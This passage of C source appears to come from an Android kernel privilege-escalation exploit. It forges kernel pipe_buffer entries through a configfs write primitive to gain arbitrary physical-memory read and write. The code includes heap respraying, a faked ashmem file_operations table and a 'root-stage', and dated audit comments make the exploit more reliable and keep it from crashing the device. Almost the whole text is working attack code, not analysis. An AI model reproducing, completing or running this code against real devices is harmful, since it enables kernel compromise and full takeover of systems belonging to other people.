 * few times, and PARK if it cannot be restored.
 *
 * A forged slot (page = our target, ops = anon_pipe_buf_ops) that is never
 * restored is armed: when the pipe is eventually released the kernel calls
 * anon_pipe_buf_release -> put_page() on a page we never referenced, and any
 * read/splice serves stale/wrong data. Returning 0 ("caller resprays") is only
 * safe if the slot really is restored, so we must not hand back a dirty pipe.
 *
 * Note this runs inside try_cfi_stage, i.e. while *ashmem_misc.fops is still
 * fake — exiting here would also free the sprayed fops page.
 */
static int pipe_restore_slot(int fd, uintptr_t buf_addr,
                             const struct user_pipe_buffer *saved,
                             const char *what) {
  for (int i = 0; i < 3; i++) {
    if (kernel_write_data(fd, buf_addr, saved, sizeof(*saved)) ==
        (ssize_t)sizeof(*saved)) {
      struct user_pipe_buffer chk;
      if (kernel_read_data(fd, buf_addr, &chk, sizeof(chk)) ==
              (ssize_t)sizeof(chk) &&
          memcmp(&chk, saved, sizeof(chk)) == 0) {
        return 1;
      }
    }
    usleep(10000);
  }
  pr_warning("%s: RESTORE FAILED buf=%016llx after 3 tries — the pipe still "
             "holds a forged pipe_buffer\n", what,
             (unsigned long long)buf_addr);
  fsync(STDERR_FILENO);
  park_forever("a forged pipe_buffer could not be restored; releasing the "
               "pipe now would put_page() a page we never referenced.");
  return 0; /* unreachable */
}

/* AUDIT R42: O_NONBLOCK + poll deadline loop — no SIGALRM/alarm interference. */
static ssize_t pipe_timed_read(int rfd, void *out, size_t len, int timeout_ms) {
  int flags = fcntl(rfd, F_GETFL);
  if (flags < 0 || fcntl(rfd, F_SETFL, flags | O_NONBLOCK) < 0) {
    return -1;
  }
  struct timespec ts;
  clock_gettime(CLOCK_MONOTONIC, &ts);
  int64_t deadline_ms = (int64_t)ts.tv_sec * 1000 + ts.tv_nsec / 1000000 + timeout_ms;
  size_t total = 0;
  ssize_t ret = -2;
  while (total < len) {
    clock_gettime(CLOCK_MONOTONIC, &ts);
    int64_t now_ms = (int64_t)ts.tv_sec * 1000 + ts.tv_nsec / 1000000;
    int64_t rem_ms = deadline_ms - now_ms;
    if (rem_ms <= 0) {
      ret = -2;
      break;
    }
    struct pollfd pfd = { .fd = rfd, .events = POLLIN, .revents = 0 };
    int pr = poll(&pfd, 1, (int)rem_ms);
    if (pr < 0) {
      if (errno == EINTR) continue;
      ret = -1;
      break;
    }
    if (pr == 0) {
      ret = -2;
      break;
    }
    if (pfd.revents & POLLNVAL) {
      ret = -1;
      break;
    }
    ssize_t n = read(rfd, (char *)out + total, len - total);
    if (n > 0) {
      total += (size_t)n;
      if (total == len) {
        ret = (ssize_t)total;
        break;
      }
      continue;
    }
    if (n == 0) {
      /* EOF / peer closed: return what we got (short read fails caller). */
      ret = (ssize_t)total;
      break;
    }
    if (errno == EAGAIN || errno == EWOULDBLOCK || errno == EINTR) {
      continue;
    }
    ret = -1;
    break;
  }
  fcntl(rfd, F_SETFL, flags);
  return ret;
}

int pipe_phys_read(
    int fd, int pipefd[2], uintptr_t buf_addr, uintptr_t direct_addr,
    void *out, size_t len) {
  /* AUDIT R42: reject boundary-exhausting/empty reads and bad target classes. */
  size_t off = (size_t)(direct_addr & (PAGE_SIZE - 1));
  if (len == 0 || off + len >= PAGE_SIZE ||
      !is_direct_ptr(direct_addr) || is_image_alias_ptr(direct_addr)) {
    return 0;
  }
  struct user_pipe_buffer saved;
  if (kernel_read_data(fd, buf_addr, &saved, sizeof(saved)) !=
      (ssize_t)sizeof(saved)) {
    return 0;
  }

  struct user_pipe_buffer pb = saved;
  pb.page = direct_to_page(direct_addr);
  pb.offset = direct_addr & (PAGE_SIZE - 1);
  /*
   * JoinChang/a.so use len+1 so the buffer is not fully consumed after a
   * full-size read. Only when it stays inside the page.
   */
  {
    size_t off = (size_t)(direct_addr & (PAGE_SIZE - 1));
    pb.len = (off + len + 1 <= PAGE_SIZE) ? (uint32_t)(len + 1) : (uint32_t)len;
  }
  pb.ops = pipe_buf_ops_addr();
  pb.flags = PIPE_BUF_FLAG_CAN_MERGE;
  pb.private = 0;

  /*
   * AUDIT P-10 (round 6, 2026-12-12): this was a bare `return 0`.
   *
   * A SHORT write here is realistic, not theoretical: configfs_write_once()
   * arms a 2s SIGALRM so a hung pread/pwrite cannot wedge the exploit, and an
   * EINTR mid-copy leaves the 40-byte pipe_buffer PARTIALLY written — possibly
   * the new page/len with the OLD ops. The caller's retry then calls
   * reset_pipe_attempt(), which closes all 480 pipes; releasing a slot that
   * pairs our forged page with anon_pipe_buf_ops runs
   * anon_pipe_buf_release() -> put_page() on a page this pipe never
   * referenced. Restore the saved slot first, exactly like the TIMEOUT and
   * normal-return paths below (pipe_restore_slot re-reads, memcmps, and parks
   * the process if it cannot put the slot back).
   */
  if (kernel_write_data(fd, buf_addr, &pb, sizeof(pb)) !=
      (ssize_t)sizeof(pb)) {
    pr_warning("pipe_phys_read: forge write short/failed buf=%016llx "
               "target=%016llx errno=%d — restoring the pipe_buffer slot\n",
               (unsigned long long)buf_addr,
               (unsigned long long)direct_addr, errno);
    fsync(STDERR_FILENO);
    if (!pipe_restore_slot(fd, buf_addr, &saved,
                           "pipe_phys_read forge short write")) {
      return 0;
    }
    return 0;
  }

  /* Blocking read (a.so does NOT set O_NONBLOCK here; its pipe_phys_read
   * disasm calls read() directly). O_NONBLOCK made .data-page reads fail
   * on PKJ110 (EAGAIN when pipe state raced). Guarded by poll so a missed
   * forge cannot hang the process (run46: slab task page read blocked).
   * NOTE: kernel_write_data succeeded above; a poll timeout means the
   * forged slot is NOT the head buffer of this pipe (stale/released slot
   * or idx mismatch) — saved.* tells us what the slot really holds. */
  ssize_t got = pipe_timed_read(pipefd[0], out, len, 300);
  if (got == -2) {
    pr_warning("pipe_phys_read TIMEOUT buf=%016llx target=%016llx "
               "off=%zu len=%zu idx=%d pipebuf=%016llx saved={page=%016llx "
               "off=%u len=%u flags=%u}\n",
               (unsigned long long)buf_addr,
               (unsigned long long)direct_addr,
               (size_t)(direct_addr & (PAGE_SIZE - 1)), len,
               pipebuf_pipe_idx, (unsigned long long)pipebuf_page_base,
               (unsigned long long)(uintptr_t)saved.page, saved.offset,
               saved.len, saved.flags);
    fsync(STDERR_FILENO);
    if (!pipe_restore_slot(fd, buf_addr, &saved, "pipe_phys_read TIMEOUT")) {
      return 0;
    }
    return 0;
  }
  if (got != (ssize_t)len) {
    pr_warning("pipe_phys_read short got=%zd want=%zu buf=%016llx "
               "target=%016llx errno=%d\n",
               got, len, (unsigned long long)buf_addr,
               (unsigned long long)direct_addr, errno);
    fsync(STDERR_FILENO);
  }
  int ok = got == (ssize_t)len;
  /*
   * AUDIT (2026-12-05): the restore result used to be discarded. If it fails,
   * the kernel keeps a forged pipe_buffer (page = our target, ops =
   * anon_pipe_buf_ops), and any later splice/read/release through this pipe
   * dereferences it. Treat a failed restore as a fatal pipe-primitive error
   * so the caller resprays instead of continuing with a corrupted pipe.
   */
  if (!pipe_restore_slot(fd, buf_addr, &saved, "pipe_phys_read")) {
    return 0;
  }
  return ok;
}

/* Drain pipe so a later phys-read is not residual from phys-write. */
static void pipe_drain_bytes(int pipefd[2], size_t nbytes) {
  char buf[256];
  int fl = fcntl(pipefd[0], F_GETFL);
  if (fl >= 0) {
    fcntl(pipefd[0], F_SETFL, fl | O_NONBLOCK);
  }
  while (nbytes > 0) {
    size_t chunk = nbytes > sizeof(buf) ? sizeof(buf) : nbytes;
    ssize_t n = read(pipefd[0], buf, chunk);
    if (n <= 0) {
      break;
    }
    nbytes -= (size_t)n;
  }
  if (fl >= 0) {
    fcntl(pipefd[0], F_SETFL, fl);
  }
}

int pipe_phys_write(
    int fd, int pipefd[2], uintptr_t buf_addr, uintptr_t direct_addr,
    const void *data, size_t len) {
  /* AUDIT R42: reject empty/overflowing writes and bad target classes. */
  size_t off = (size_t)(direct_addr & (PAGE_SIZE - 1));
  if (len == 0 || off + len > PAGE_SIZE ||
      !is_direct_ptr(direct_addr) || is_image_alias_ptr(direct_addr)) {
    return 0;
  }
  struct user_pipe_buffer saved;
  if (kernel_read_data(fd, buf_addr, &saved, sizeof(saved)) !=
      (ssize_t)sizeof(saved)) {
    return 0;
  }

  /*
   * Do NOT fully empty the pipe here: reclaim markers keep the pipe_buffer
   * live (head!=tail). Full drain releases the slot and later forge misses.
   */
  struct user_pipe_buffer pb = saved;
  pb.page = direct_to_page(direct_addr);
  pb.offset = direct_addr & (PAGE_SIZE - 1);
  pb.len = 0;
  pb.ops = pipe_buf_ops_addr();
  pb.flags = PIPE_BUF_FLAG_CAN_MERGE;
  pb.private = 0;

  /*
   * AUDIT P-10 (round 6, 2026-12-12): bare `return 0` here left a PARTIALLY
   * forged pipe_buffer installed when configfs_write_once() came back short
   * (its 2s SIGALRM can interrupt the copy with EINTR), e.g. the new page with
   * the old ops. reset_pipe_attempt() then closes all 480 pipes and
   * anon_pipe_buf_release() -> put_page()s a page the pipe never referenced.
   * Restore before returning, same as the TIMEOUT and normal paths below.
   */
  if (kernel_write_data(fd, buf_addr, &pb, sizeof(pb)) !=
      (ssize_t)sizeof(pb)) {
    pr_warning("pipe_phys_write: forge write short/failed buf=%016llx "
               "target=%016llx errno=%d — restoring the pipe_buffer slot\n",
               (unsigned long long)buf_addr,
               (unsigned long long)direct_addr, errno);
    fsync(STDERR_FILENO);
    if (!pipe_restore_slot(fd, buf_addr, &saved,
                           "pipe_phys_write forge short write")) {
      return 0;
    }
    return 0;
  }

  /* CAN_MERGE write merges into the forged buffer (len=0), so it cannot
   * block on a full pipe; still guard with POLLOUT so a broken pipe state
   * (write end closed / forged slot consumed) cannot hang us. */
  struct pollfd wpfd;
  wpfd.fd = pipefd[1];
  wpfd.events = POLLOUT;
  wpfd.revents = 0;
  int wpr = poll(&wpfd, 1, 300);
  /* AUDIT R42: require pure POLLOUT — POLLERR/POLLHUP must restore and bail. */
  if (!(wpr > 0 && (wpfd.revents & POLLOUT) &&
        !(wpfd.revents & (POLLERR | POLLHUP)))) {
    pr_warning("pipe_phys_write TIMEOUT/poll-err buf=%016llx target=%016llx len=%zu "
               "poll=%d revents=0x%x\n",
               (unsigned long long)buf_addr,
               (unsigned long long)direct_addr, len, wpr, wpfd.revents);
    fsync(STDERR_FILENO);
    if (!pipe_restore_slot(fd, buf_addr, &saved, "pipe_phys_write poll fail")) {
      return 0;
    }
    return 0;
  }
  /* AUDIT R42: block SIGPIPE on this thread while writing, consume any pending
   * SIGPIPE with zero-timeout sigtimedwait before restoring the mask, and arm
   * a 2s alarm (saving/restoring the prior SIGALRM handler) against a stuck write
   * so write always returns and pipe_restore_slot below always runs. */
  sigset_t wp_sigset, wp_oldmask;
  sigemptyset(&wp_sigset);
  sigaddset(&wp_sigset, SIGPIPE);
  pthread_sigmask(SIG_BLOCK, &wp_sigset, &wp_oldmask);
  struct sigaction wp_sa_new, wp_sa_old;
  memset(&wp_sa_new, 0, sizeof(wp_sa_new));
  wp_sa_new.sa_handler = pipe_alarm_nop;
  sigemptyset(&wp_sa_new.sa_mask);
  wp_sa_new.sa_flags = 0; /* no SA_RESTART: alarm interrupts a stuck write */
  sigaction(SIGALRM, &wp_sa_new, &wp_sa_old);
  alarm(2);
  ssize_t wrote = write(pipefd[1], data, len);
  alarm(0);
  sigaction(SIGALRM, &wp_sa_old, NULL);
  {
    struct timespec wp_zero_ts = {0, 0};
    while (sigtimedwait(&wp_sigset, NULL, &wp_zero_ts) < 0 && errno == EINTR) {
      /* retry zero-timeout drain of a pending SIGPIPE */
    }
  }
  pthread_sigmask(SIG_SETMASK, &wp_oldmask, NULL);
  int ok = wrote == (ssize_t)len;
  /*
   * NO drain here — and this is the fix for run48 root-stage TIMEOUTs.
   *
   * a.so's pipe_phys_write does NOT drain. Draining empties the pipe:
   * kernel advances tail to head, so poll() sees pipe_empty and later
   * phys-reads block (poll 300ms → TIMEOUT) even though we forge
   * bufs[tail].len back up — poll_pipe keys on head==tail, not the
   * forged len. Keeping the write's bytes in bufs[tail] (len=wrote>0,
   * tail untouched via CAN_MERGE) leaves the pipe readable, and the
   * next phys-read forges the same fixed pipebuf_addr slot again.
   *
   * Residual-data risk (read64 ok=0 value=5f6365737562656e) is gone:
   * every read path re-forges page+len before poll/read, so the
   * leftover bytes are never served.
   */
  if (!pipe_restore_slot(fd, buf_addr, &saved, "pipe_phys_write")) {
    return 0;
  }
  return ok;
}

void forge_pipe_buffers_on_page(
    int fd, uintptr_t base, uintptr_t direct_addr, size_t len, int for_write) {
  struct user_pipe_buffer pb;
  memset(&pb, 0, sizeof(pb));
  pb.page = direct_to_page(direct_addr);
  pb.offset = direct_addr & (PAGE_SIZE - 1);
  if (for_write) {
    pb.len = 0;
  } else {
    size_t off = (size_t)(direct_addr & (PAGE_SIZE - 1));
    pb.len = (off + len + 1 <= PAGE_SIZE) ? (uint32_t)(len + 1) : (uint32_t)len;
  }
  pb.ops = pipe_buf_ops_addr();
  pb.flags = PIPE_BUF_FLAG_CAN_MERGE;

  for (size_t off = 0; off < PIPE_SLAB_SIZE; off += PIPE_OBJECT_SIZE) {
    kernel_write_data(fd, base + off, &pb, sizeof(pb));
  }
}

int pipe_phys_read_data(int fd, uintptr_t direct_addr, void *out, size_t len) {
  // AUDIT R42: also reject len == 0 and out-of-range pipe index.
  if (pipebuf_page_base == 0 || pipebuf_pipe_idx < 0 ||
      pipebuf_pipe_idx >= PIPE_RECLAIM) {
    return 0;
  }
  if (len == 0 || !is_direct_ptr(direct_addr) || is_image_alias_ptr(direct_addr) ||
      (direct_addr & (PAGE_SIZE - 1)) + len > PAGE_SIZE) {
    return 0;
  }
  /*
   * AUDIT (2026-12-05): a read that ends exactly at the page boundary forces
   * pb.len == len (see pipe_phys_read), which fully consumes the forged
   * pipe_buffer. The kernel then runs anon_pipe_buf_release() on a page we
   * forged without ever taking a reference: it either put_page()s a slab or
   * image page (refcount underflow) or stashes it in pipe->tmp_page, after
   * which a later user write is copied into that kernel page. Refuse the
   * boundary case rather than take that risk.
   */
  if ((direct_addr & (PAGE_SIZE - 1)) + len == PAGE_SIZE) {
    pr_warning("pipe_phys_read_data refusing page-boundary read target=%016llx "
               "off=%zu len=%zu (would fully consume the forged buffer)\n",
               (unsigned long long)direct_addr,
               (size_t)(direct_addr & (PAGE_SIZE - 1)), len);
    fsync(STDERR_FILENO);
    return 0;
  }

  if (!pipebuf_addr) {
    // AUDIT R42: never blind-forge the whole page (no slot restore guarantee).
    pr_warning("pipe_phys_read_data refusing blind page forge target=%016llx "
               "len=%zu (pipebuf_addr unknown)\n",
               (unsigned long long)direct_addr, len);
    fsync(STDERR_FILENO);
    return 0;
  }
  int *pipefd = pipe_fds_reclaim[pipebuf_pipe_idx];
  return pipe_phys_read(fd, pipefd, pipebuf_addr, direct_addr, out, len);
}

int pipe_phys_write_data(
    int fd, uintptr_t direct_addr, const void *data, size_t len) {
  // AUDIT R42: guard pipebuf_pipe_idx range and keep len==0 rejection.
  if (pipebuf_page_base == 0 || pipebuf_pipe_idx < 0 ||
      pipebuf_pipe_idx >= PIPE_RECLAIM) {
    return 0;
  }
  if (len == 0 || !is_direct_ptr(direct_addr) || is_image_alias_ptr(direct_addr) ||
      (direct_addr & (PAGE_SIZE - 1)) + len > PAGE_SIZE) {
    return 0;
  }

  if (!pipebuf_addr) {
    // AUDIT R42: never blind-forge the whole page (no slot restore guarantee).
    pr_warning("pipe_phys_write_data refusing blind page forge target=%016llx "
               "len=%zu (pipebuf_addr unknown)\n",
               (unsigned long long)direct_addr, len);
    fsync(STDERR_FILENO);
    return 0;
  }
  int *pipefd = pipe_fds_reclaim[pipebuf_pipe_idx];
  return pipe_phys_write(fd, pipefd, pipebuf_addr, direct_addr, data, len);
}

uint64_t pipe_read64(int fd, uintptr_t direct_addr) {
  uint64_t value = 0;
  pipe_phys_read_data(fd, direct_addr, &value, sizeof(value));
  return value;
}

uint32_t pipe_read32(int fd, uintptr_t direct_addr) {
  uint32_t value = 0;
  pipe_phys_read_data(fd, direct_addr, &value, sizeof(value));
  return value;
}

int pipe_write64(int fd, uintptr_t direct_addr, uint64_t value) {
  return pipe_phys_write_data(fd, direct_addr, &value, sizeof(value));
}

int install_pipe_physrw(int fd) {
  /*
   * ASO path: run_main_route_threads() already finished — nothing services
   * pipe_prepare_request. Calling prepare_pipe_buffer_page() directly.
   * (Old wait-for-flag only works while main route loop is still running.)
   */
  if (pipebuf_page_base == 0) {
    pr_info("phys step: prepare_pipe_buffer_page (direct; no route waiter)\n");
    fsync(STDERR_FILENO);
    pipebuf_page_base = prepare_pipe_buffer_page();
    pr_info("phys step: pipebuf_page_base=%016zx\n", pipebuf_page_base);
    fsync(STDERR_FILENO);
    if (!pipebuf_page_base || pipebuf_page_base == (uintptr_t)-1) {
      /*
       * AUDIT P-2 (round 4, 2026-12-12): was pr_error() -> exit. We are inside
       * install_child_root <- try_cfi_stage with *ashmem_misc.fops already
       * fake; exiting here skips try_cfi_stage's fail: restore and leaves a
       * dangling file_operations table. Return 0 so the caller restores.
       */
      pr_warning("phys step: pipe page prepare failed — returning failure so "
                 "the caller restores *ashmem_misc.fops\n");
      fsync(STDERR_FILENO);
      pipebuf_page_base = 0; /* do not leave -1 in the global */
      return 0;
    }
  }

  /*
   * AUDIT (2026-12-05): page_base comes from the KernelSnitch leak and was
   * used for configfs writes (proof page) with NO address-class check.
   * prepare_kernel_page only page-aligns the leaked value; main.c's own
   * KERNELSNITCH_ONLY diagnostic admits the leak can land in an unexpected
   * class. A configfs write into kernel text/vmalloc panics on oops.
   * The previous roundtrip "check" was a tautology
   * (page_to_direct(direct_to_page(x)) == x & ~0xfff for every in-range x),
   * so it validated nothing.
   */
  if (!is_direct_ptr(page_base) || is_image_alias_ptr(page_base)) {
    /* AUDIT P-2 (round 4): was pr_error() -> exit inside the dirty window. */
    pr_warning("phys step: page_base=%016zx is not a physmap heap page — "
               "refusing configfs writes（返回失败，交给调用方恢复 fops）\n",
               (size_t)page_base);
    fsync(STDERR_FILENO);
    return 0;
  }
  uintptr_t proof_addr = page_base + PHYSRW_PROOF_OFF;
  if ((proof_addr & ~(ORDER3_SIZE - 1)) != page_base) {
    /* AUDIT P-2 (round 4): was pr_error() -> exit inside the dirty window. */
    pr_warning("phys step: proof_addr %016zx escapes page_base %016zx"
               "（返回失败，交给调用方恢复 fops）\n",
               (size_t)proof_addr, (size_t)page_base);
    fsync(STDERR_FILENO);
    return 0;
  }
  if (!pipe_reclaim_cache_gate(fd)) {
    /*
     * Gate is HARD again (2026-08-11): pipebuf page must sit in a
     * usercopy-marked kmalloc cache (cg-2k etc). When it lands on an
     * unmarked slab (e.g. pipe_inode_info cache, run20/21 slab=
     * 0xffffff8001cf8a00), configfs read of the page panics
     * HARDENED_USERCOPY. Returning 0 here lets try_cfi_stage respray
     * instead of panicking in find_pipe_buffer().
     */
    pr_warning("phys step cache gate FAILED slab=%016zx want=%016zx "
               "(respray; unmarked slab would panic configfs read)\n",
               candidate_slab_cache, kmalloc_pipe_cache);
    fsync(STDERR_FILENO);
    return 0;
  }

  /*
   * Drain each reclaim pipe to empty BEFORE writing markers: residual
   * bytes (from prior attempts/tests) would CAN_MERGE onto the marker,
   * making pb.len != i+1 so find_pipe_buffer() misses (scan=0/0/0).
   * This is a major cause of the flaky pipe-probe failures.
   */
  for (size_t i = 0; i < PIPE_RECLAIM; i++) {
    pipe_drain_bytes(pipe_fds_reclaim[i], 65536);
  }

  char marker[PIPE_RECLAIM];
  memset(marker, 0x61, sizeof(marker));
  /*
   * AUDIT P-2 (round 4, 2026-12-12): this was SYSCHK(write(...)), i.e. an
   * IMPLICIT pr_error() -> exit inside the dirty window. It is the single most
   * dangerous site in this file because grepping for pr_error() cannot see it:
   * SYSCHK is a macro. A marker write failing (EPIPE/ENOMEM under pressure) is
   * a plausible runtime condition, not a defensive assert.
   *
   * Accumulate instead of exiting: a pipe whose marker did not land simply
   * will not match in find_pipe_buffer(), which already reports "not located"
   * and returns 0 -> caller restores the fops table.
   */
  int marker_fail = 0;
  for (size_t i = 0; i < PIPE_RECLAIM; i++) {
    if (write(pipe_fds_reclaim[i][1], marker, i + 1) != (ssize_t)(i + 1)) {
      pr_warning("phys step: marker write %zu/%d failed errno=%d — that pipe "
                 "will not match in the probe\n", i, (int)PIPE_RECLAIM, errno);
      fsync(STDERR_FILENO);
      marker_fail++;
    }
  }
  if (marker_fail == (int)PIPE_RECLAIM) {
    pr_warning("phys step: ALL %d marker writes failed — giving up this "
               "attempt（返回失败，交给调用方恢复 fops）\n",
               (int)PIPE_RECLAIM);
    fsync(STDERR_FILENO);
    return 0;
  }

  int found = find_pipe_buffer(fd, pipebuf_page_base);
  if (!found) {
    pr_warning("phys pipe probe found=0 pipebuf=%016zx scan=%d/%d/%d "
               "(pipe_buffer not located)\n",
               pipebuf_addr, pipe_scan_vmemmap, pipe_scan_ops, pipe_scan_len);
    return 0;
  }
  pr_info("phys step pipe probe found=%d pipebuf=%016zx idx=%d scan=%d/%d/%d\n",
          found, pipebuf_addr, pipebuf_pipe_idx, pipe_scan_vmemmap,
          pipe_scan_ops, pipe_scan_len);
  if (!pipe_cache_gate_ok) {
    pipe_cache_gate_ok = 2;
  }

  /*
   * Order: all reads, then write64, then string write.
   * String CAN_MERGE write used to run before write64 and left pipe state that
   * made the 8-byte write miss the proof page (r64=1 w64=0, after=seed).
   */
  char seed[] = PHYS_READ_TAG;
  if (kernel_write_data(fd, proof_addr, seed, sizeof(seed)) !=
      (ssize_t)sizeof(seed)) {
    return 0;
  }

  memset(physrw_readback, 0, sizeof(physrw_readback));
  physrw_read_ok =
    pipe_phys_read_data(fd, proof_addr, physrw_readback, sizeof(seed));
  pr_info("phys step probed read done ok=%d idx=%d\n",
          physrw_read_ok, pipebuf_pipe_idx);
  fsync(STDERR_FILENO);

  uintptr_t proof64_addr = proof_addr + 0x100;
  uint64_t seed64 = PHYS64_SEED;
  uint64_t next64 = PHYS64_NEXT;
  if (kernel_write_data(fd, proof64_addr, &seed64, sizeof(seed64)) !=
      (ssize_t)sizeof(seed64)) {
    /* AUDIT P-2 (round 4): was pr_error() -> exit inside the dirty window.
     * configfs writes are known-flaky here, so this is a realistic path. */
    pr_warning("phys step seed64 configfs write failed — returning failure so "
               "the caller restores *ashmem_misc.fops\n");
    fsync(STDERR_FILENO);
    return 0;
  }
  physrw_read64_before = pipe_read64(fd, proof64_addr);
  physrw_read64_ok = physrw_read64_before == seed64;
  pr_info("phys step read64 done ok=%d value=%016zx\n",
          physrw_read64_ok, physrw_read64_before);
  fsync(STDERR_FILENO);

  physrw_write64_value = next64;
  physrw_write64_ok = pipe_write64(fd, proof64_addr, next64);
  kernel_read_data(
      fd, proof64_addr, &physrw_read64_after, sizeof(physrw_read64_after));
  physrw_write64_ok =
    physrw_write64_ok && physrw_read64_after == physrw_write64_value;
  pr_info("phys step write64 done ok=%d after=%016zx\n", physrw_write64_ok,
          physrw_read64_after);
  fsync(STDERR_FILENO);

  char overwrite[] = PHYS_WRITE_TAG;
  physrw_write_ok =
    pipe_phys_write_data(fd, proof_addr, overwrite, sizeof(overwrite));
  pr_info("phys step probed write done ok=%d\n", physrw_write_ok);
  fsync(STDERR_FILENO);
  kernel_read_data(fd, proof_addr, physrw_after_write, sizeof(overwrite));
  physrw_write_ok =
    physrw_write_ok &&
    memcmp(physrw_after_write, overwrite, sizeof(overwrite)) == 0;

  return physrw_read_ok &&
         memcmp(physrw_readback, seed, sizeof(seed)) == 0 &&
         physrw_read64_ok && physrw_write64_ok && physrw_write_ok;
}
